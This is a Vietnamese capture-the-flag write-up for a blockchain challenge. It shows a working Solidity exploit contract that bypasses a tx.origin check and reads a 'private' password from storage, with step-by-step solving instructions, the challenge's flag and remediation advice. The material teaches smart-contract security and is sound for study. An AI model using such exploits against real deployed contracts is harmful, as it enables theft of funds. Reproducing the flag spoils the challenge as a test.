---
title: "Gateway"
ctf_event: "CSS_CTF_2026"
category: "blockchain"
difficulty: "Easy"
points: 50
date: "2026-10-01"
operator: "r00tK1ngX"
flag: "CSSCTF{CSS{B451C_BL0CKCH41N_5K1LL5}}"
tags: [blockchain, solidity, smart-contracts, tx-origin, keccak256, storage-slots]
---

# 🚩 [WRITEUP] GATEWAY (BLOCKCHAIN)

## 01. TỔNG QUAN TÁC CHIẾN (EXECUTIVE SUMMARY)
> **Tóm tắt cốt lõi**: Thử thách **Gateway** là bài mở màn (Gatekeeper challenge) kinh điển của mảng **Smart Contract Security / EVM Exploitation**. Bài toán yêu cầu người chơi mở khóa 3 cánh cổng (3 doors) của contract `Gate.sol` thông qua việc tương tác gián tiếp bằng một exploit contract nhằm vượt qua kiểm tra `tx.origin != msg.sender`, nạp ether để kích hoạt hàm nhận tiền `receive()`, và giải mã khóa `bytes32 password` được lưu trữ trên EVM storage (hoặc tính toán trước qua preimage keccak256).
- **Mục tiêu**: Làm cho biến trạng thái `gate.solved() == true`, kích hoạt `Setup.isSolved() == true` để rút Flag từ Netcat daemon.
- **Lỗ hổng chính**: 
  1. Phụ thuộc sai lầm vào giả định biến `private` là bí mật (EVM storage slots hoàn toàn công khai, ai cũng đọc được bằng `eth_getStorageAt`).
  2. Sử dụng `tx.origin != msg.sender` để ngăn cản EOA nhưng dễ dàng bị bypass bằng cách bọc giao dịch qua một Contract trung gian (Attack / Proxy Contract).

---

## 02. TRINH SÁT & MỔ XẺ MÃ NGUỒN (RECON & ROOT CAUSE ANALYSIS)
### A. Triage Ban Đầu (Source Code & Architecture Probing)
Hệ thống cung cấp 2 file mã nguồn Solidity: `Gate.sol` và `Setup.sol`.
Giao tiếp hạ tầng qua daemon TCP tại `nc 34.116.80.78 31337`, tự động spawn một phiên Anvil private EVM node tại cổng `8545` kèm RPC URL, Private Key của player với số dư ban đầu `5000 ETH`, và địa chỉ `Setup contract`.

```solidity
// Gate.sol
contract Gate {
    address public owner;      // slot 0
    bytes32 private password;  // slot 1
    bool private stepped;      // slot 2 (byte 0)
    bool private funded;       // slot 2 (byte 1)
    bool public solved;        // slot 2 (byte 2)

    constructor() payable {
        owner = msg.sender;
        password = keccak256(abi.encodePacked("gateway to the flag"));
    }

    function enter() external {
        require(tx.origin != msg.sender, "Gate: must be called from a contract");
        stepped = true;
    }

    receive() external payable {
        require(stepped, "Gate: complete door 1 first");
        require(msg.value > 0, "Gate: send some ether");
        funded = true;
    }

    function claim(bytes32 _password) external {
        require(stepped, "Gate: complete door 1 first");
        require(funded, "Gate: complete door 2 first");
        require(_password == password, "Gate: wrong password");
        solved = true;
    }
}
```

### B. Mổ Xẻ 3 Cánh Cửa (Three Clearance Doors)
1. **Door 1 (`enter`)**:
   - `require(tx.origin != msg.sender, "Gate: must be called from a contract");`
   - `tx.origin` là địa chỉ tài khoản Externally Owned Account (EOA) khởi tạo giao dịch gốc.
   - `msg.sender` là địa chỉ thực thể gọi trực tiếp hàm hiện tại.
   - Nếu gọi trực tiếp từ ví EOA cá nhân: `tx.origin == msg.sender` $\rightarrow$ Revert.
   - Khi triển khai một Contract trung gian (`Exploit`), `Exploit` gọi `gate.enter()` $\rightarrow$ `tx.origin` vẫn là ví EOA, nhưng `msg.sender` chính là `address(Exploit)` $\rightarrow$ `tx.origin != msg.sender` $\rightarrow$ Vượt qua kiểm tra!

2. **Door 2 (`receive`)**:
   - `require(stepped, "Gate: complete door 1 first");`
   - `require(msg.value > 0, "Gate: send some ether");`
   - Contract `Exploit` chỉ cần thực hiện low-level call chuyển kèm `msg.value > 0` (ví dụ `0.01 ETH`):
     ```solidity
     (bool s, ) = _gate.call{value: msg.value}("");
     require(s, "transfer failed");
     ```

3. **Door 3 (`claim`)**:
   - `require(_password == password, "Gate: wrong password");`
   - Mặc dù `password` được khai báo `private`, trên blockchain không có gì là bí mật:
     - **Cách 1 (Static Cryptanalysis)**: Khóa được tạo từ `keccak256(abi.encodePacked("gateway to the flag"))`. Ta có thể tính trước giá trị băm này: `0x90cd83d75da724f03cbd4c1bd73dbfca4325ab5c4930082484b6f6aa9234d70b`.
     - **Cách 2 (On-chain Storage Dump)**: Do `owner` chiếm slot 0 (20 bytes), biến `bytes32 password` nằm trọn vẹn tại Storage Slot 1. Lệnh `w3.eth.get_storage_at(gate_addr, 1)` trả về chính xác giá trị hash này.

---

## 03. TƯ DUY NGƯỜI RA ĐỀ (CHALLENGE AUTHOR MINDSET & INTENT)
- 🎯 **Ý đồ cốt lõi**:
  - Giúp thí sinh làm quen với quy trình tác chiến Blockchain CTF: kết nối RPC, quản lý Private Key, tương tác với hợp đồng thông minh qua thư viện (`web3.py`), biên dịch và deploy exploit contract (`solcx`).
  - Kiểm tra kiến thức nền tảng về sự khác biệt giữa `tx.origin` và `msg.sender`.
  - Phá bỏ lầm tưởng phổ biến của lập trình viên Web2 khi mới tiếp cận Web3: từ khóa `private` trong Solidity chỉ có tác dụng ngăn các contract khác gọi hoặc kế thừa trong mã nguồn, hoàn toàn không mã hóa dữ liệu trên ledger.

- 🕳️ **Bẫy tâm lý & Rabbit Holes**:
  - Nhiều người mới thường dùng Metamask / Foundry cast gọi trực tiếp hàm `enter()` và bị chặn bởi `tx.origin != msg.sender`.
  - Lưu ý về storage packing: các biến boolean `stepped`, `funded`, `solved` được Solidity nén chung vào Slot 2 (mỗi biến 1 byte) chứ không nằm riêng lẻ ở các slot 2, 3, 4 như chú thích gây nhiễu trong code.

---

## 04. QUY TRÌNH KHAI THÁC CHI TIẾT (STEP-BY-STEP EXPLOITATION)
1. **Khởi tạo môi trường**: Kết nối `nc 34.116.80.78 31337`, chọn Option `1` với ticket `DTU_CTF` để spawn Anvil instance.
2. **Xây dựng Exploit Contract**:
   ```solidity
   // SPDX-License-Identifier: MIT
   pragma solidity ^0.8.19;

   interface IGate {
       function enter() external;
       function claim(bytes32 _password) external;
   }

   contract Exploit {
       function attack(address payable _gate) external payable {
           IGate(_gate).enter();
           (bool s, ) = _gate.call{value: msg.value}("");
           require(s, "transfer failed");
           bytes32 pw = keccak256(abi.encodePacked("gateway to the flag"));
           IGate(_gate).claim(pw);
       }
   }
   ```
3. **Thực thi tấn công**:
   - Biên dịch bằng `solcx` version `0.8.19`.
   - Deploy `Exploit` lên Anvil testnet.
   - Gọi `exploit.attack(gate_addr)` kèm `0.01 ETH`.
4. **Kiểm tra trạng thái**: `Setup.isSolved()` trả về `True`.
5. **Khai thác Flag**: Kết nối lại Netcat daemon, chọn Option `3` để lấy chuỗi cờ `CSS{B451C_BL0CKCH41N_5K1LL5}`, bọc vào định dạng flag của giải `CSSCTF{...}`.

---

## 05. CHIẾN LỢI PHẨM & CỜ ĐÃ CHIẾM ĐOẠT (FLAG CAPTURE)
```ini
[░▒▓█ ⚡ VERIFIED CTFD FLAG CAPTURE █▓▒░]
Raw Netcat Token: CSS{B451C_BL0CKCH41N_5K1LL5}
Final Platform Flag: CSSCTF{CSS{B451C_BL0CKCH41N_5K1LL5}}
Status: CORRECT (+50 Points)
```

---

## 06. KIẾN THỨC VÀ BÀI HỌC RÚT RA (KEY TAKEAWAYS & LESSONS LEARNED)
- 🧠 **EVM Storage Transparency**: Mọi dữ liệu lưu trong storage slots đều công khai. Không bao giờ lưu trữ mật khẩu, secret key, seed phrase dưới dạng biến `private` trên smart contract.
- ⚙️ **tx.origin vs msg.sender**: Không bao giờ sử dụng `tx.origin` để phân quyền hoặc xác thực người dùng do nguy cơ tấn công lừa đảo ủy quyền (Phishing / Proxy Call).
- 🛠️ **Python Web3 & Solcx Workflow**: Kết hợp `web3.py` và `py-solc-x` tạo thành vũ khí tự động hóa cực nhanh cho các bài thi Blockchain CTF mà không cần setup Hardhat/Foundry cồng kềnh.

---

## 07. GÓC NHÌN PHÒNG THỦ (REMEDIATION & SECURE DESIGN)
- Nếu thực sự muốn ngăn chặn contract gọi hàm (dù không khuyến khích trong thiết kế Web3 mở): sử dụng `msg.sender == tx.origin` hoặc kiểm tra code length của caller:
  ```solidity
  require(msg.sender == tx.origin, "Caller must be an EOA");
  ```
  *(Lưu ý: kiểm tra `extcodesize == 0` vẫn có thể bị bypass nếu hàm được gọi từ trong constructor của contract tấn công).*
- Đối với cơ chế xác thực bí mật: sử dụng **Zero-Knowledge Proofs (ZKP)** hoặc **Commit-Reveal Schemes**, hoặc ký số cryptographic signatures (EIP-712) từ server off-chain được tin cậy.
